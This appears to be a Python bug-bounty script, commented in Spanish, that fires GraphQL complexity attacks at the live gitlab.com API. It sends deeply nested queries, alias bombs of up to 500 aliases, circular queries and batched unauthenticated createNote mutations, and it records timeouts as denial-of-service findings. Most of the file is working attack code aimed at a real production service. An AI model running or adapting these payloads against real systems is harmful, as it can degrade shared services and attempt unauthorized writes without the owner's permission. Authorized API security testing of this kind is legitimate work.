"""
🟠 PARED #2: GraphQL Complexity Bomb
Test límites de profundidad, complejidad y aliases
"""
import requests
import json
import time

class GraphQLComplexityBomber:
    def __init__(self):
        self.url = 'https://gitlab.com/api/graphql'
        self.findings = []
    
    def test_nested_depth(self, max_depth=15):
        """Test profundidad máxima permitida"""
        
        print(f"\n🎯 Testing Nested Query Depth (max: {max_depth})")
        print("="*60)
        
        for depth in [5, 10, 15, 20]:
            if depth > max_depth:
                break
            
            # Construir query nested
            query = "query DepthTest { projects(first: 1) { nodes {"
            
            for i in range(depth):
                query += " mergeRequests { nodes { author { "
            
            query += " username "
            
            for i in range(depth):
                query += " } } }"
            
            query += " } } }"
            
            print(f"\n   Depth {depth}:")
            
            try:
                start = time.time()
                r = requests.post(
                    self.url,
                    json={'query': query},
                    timeout=20
                )
                elapsed = time.time() - start
                
                if r.status_code == 200:
                    data = r.json()
                    
                    if 'errors' in data:
                        error = data['errors'][0].get('message', '')
                        
                        if 'depth' in error.lower() or 'complexity' in error.lower():
                            print(f"      🔒 Blocked at depth {depth}: {error[:50]}")
                            break
                        else:
                            print(f"      ⚠️  Error: {error[:50]}")
                    else:
                        print(f"      ✅ ALLOWED (took {elapsed:.2f}s)")
                        
                        if depth >= 10:
                            self.findings.append({
                                'type': 'Deep Nesting Allowed',
                                'depth': depth,
                                'time': elapsed,
                                'severity': 'MEDIUM'
                            })
                
                time.sleep(1)
                
            except requests.Timeout:
                print(f"      ⏱️  TIMEOUT at depth {depth} (possible DoS)")
                self.findings.append({
                    'type': 'Query Timeout',
                    'depth': depth,
                    'severity': 'HIGH'
                })
                break
            except Exception as e:
                print(f"      ❌ Error: {e}")
    
    def test_alias_bomb(self, num_aliases=100):
        """Test límite de aliases (bypass rate limiting)"""
        
        print(f"\n🎯 Testing Alias Bombing ({num_aliases} aliases)")
        print("="*60)
        
        for count in [10, 50, 100, 500]:
            if count > num_aliases:
                break
            
            query = "query AliasTest {\n"
            
            for i in range(count):
                query += f'  user{i}: user(username: "gitlab-bot") {{ username }}\n'
            
            query += "}"
            
            print(f"\n   {count} aliases:")
            
            try:
                start = time.time()
                r = requests.post(
                    self.url,
                    json={'query': query},
                    timeout=30
                )
                elapsed = time.time() - start
                
                if r.status_code == 200:
                    data = r.json()
                    
                    if 'errors' in data:
                        error = data['errors'][0].get('message', '')
                        print(f"      🔒 Blocked: {error[:60]}")
                        break
                    else:
                        print(f"      🚨 EXECUTED! Took {elapsed:.2f}s")
                        
                        if count >= 50:
                            self.findings.append({
                                'type': 'Alias Bomb Allowed',
                                'count': count,
                                'time': elapsed,
                                'severity': 'HIGH'
                            })
                
                time.sleep(2)
                
            except requests.Timeout:
                print(f"      ⏱️  TIMEOUT (DoS vector!)")
                self.findings.append({
                    'type': 'Alias DoS',
                    'count': count,
                    'severity': 'CRITICAL'
                })
                break
            except Exception as e:
                print(f"      ❌ Error: {e}")
    
    def test_circular_query(self):
        """Test query circular (project → users → projects)"""
        
        print(f"\n🎯 Testing Circular Queries")
        print("="*60)
        
        query = """
        query CircularTest {
            projects(first: 2) {
                nodes {
                    name
                    mergeRequests(first: 3) {
                        nodes {
                            author {
                                username
                                authoredMergeRequests(first: 3) {
                                    nodes {
                                        project {
                                            name
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
        """
        
        try:
            start = time.time()
            r = requests.post(
                self.url,
                json={'query': query},
                timeout=20
            )
            elapsed = time.time() - start
            
            if r.status_code == 200:
                data = r.json()
                
                if 'errors' in data:
                    print(f"   🔒 Blocked: {data['errors'][0].get('message')}")
                else:
                    print(f"   🚨 CIRCULAR QUERY ALLOWED (took {elapsed:.2f}s)")
                    self.findings.append({
                        'type': 'Circular Query',
                        'time': elapsed,
                        'severity': 'MEDIUM'
                    })
            
        except requests.Timeout:
            print(f"   ⏱️  TIMEOUT (DoS risk)")
        except Exception as e:
            print(f"   ❌ Error: {e}")
    
    def test_batch_mutations(self):
        """Test múltiples mutations en una request"""
        
        print(f"\n🎯 Testing Batch Mutations")
        print("="*60)
        
        # Mutation que NO debería funcionar sin auth/project
        query = """
        mutation BatchTest {
            m1: createNote(input: {noteableId: "1", body: "test"}) { errors }
            m2: createNote(input: {noteableId: "1", body: "test"}) { errors }
            m3: createNote(input: {noteableId: "1", body: "test"}) { errors }
            m4: createNote(input: {noteableId: "1", body: "test"}) { errors }
            m5: createNote(input: {noteableId: "1", body: "test"}) { errors }
        }
        """
        
        try:
            r = requests.post(
                self.url,
                json={'query': query},
                timeout=10
            )
            
            if r.status_code == 200:
                data = r.json()
                
                if 'errors' in data:
                    # Esperado
                    print(f"   🔒 Blocked (expected)")
                else:
                    # Si NO hay errores = problema
                    print(f"   🚨 BATCH MUTATIONS EXECUTED!")
                    self.findings.append({
                        'type': 'Batch Mutations',
                        'severity': 'HIGH'
                    })
        
        except Exception as e:
            print(f"   ❌ Error: {e}")
    
    def generate_report(self):
        """Generar reporte"""
        
        report = {
            'test_type': 'GraphQL Complexity',
            'total_findings': len(self.findings),
            'findings': self.findings
        }
        
        with open('GitLabHunt/graphql_complexity_report.json', 'w') as f:
            json.dump(report, f, indent=2)
        
        return report


def main():
    print("="*70)
    print("🟠 GRAPHQL COMPLEXITY BOMBER")
    print("="*70)
    print("Testing: Depth limits, Alias bombs, Circular queries")
    print("="*70)
    
    bomber = GraphQLComplexityBomber()
    
    # TESTS
    bomber.test_nested_depth(max_depth=20)
    bomber.test_alias_bomb(num_aliases=500)
    bomber.test_circular_query()
    bomber.test_batch_mutations()
    
    # Reporte
    print("\n" + "="*70)
    print("📊 COMPLEXITY BOMBING REPORT")
    print("="*70)
    
    report = bomber.generate_report()
    
    if report['total_findings'] > 0:
        print(f"\n🚨 ISSUES FOUND: {report['total_findings']}\n")
        
        for finding in report['findings']:
            print(f"   [{finding['severity']}] {finding['type']}")
            if 'depth' in finding:
                print(f"      Depth: {finding['depth']}")
            if 'count' in finding:
                print(f"      Count: {finding['count']}")
            if 'time' in finding:
                print(f"      Time: {finding['time']:.2f}s")
            print()
    else:
        print("\n✅ GraphQL has good complexity protections\n")
    
    print(f"💾 Report saved: GitLabHunt/graphql_complexity_report.json\n")


if __name__ == "__main__":
    main()
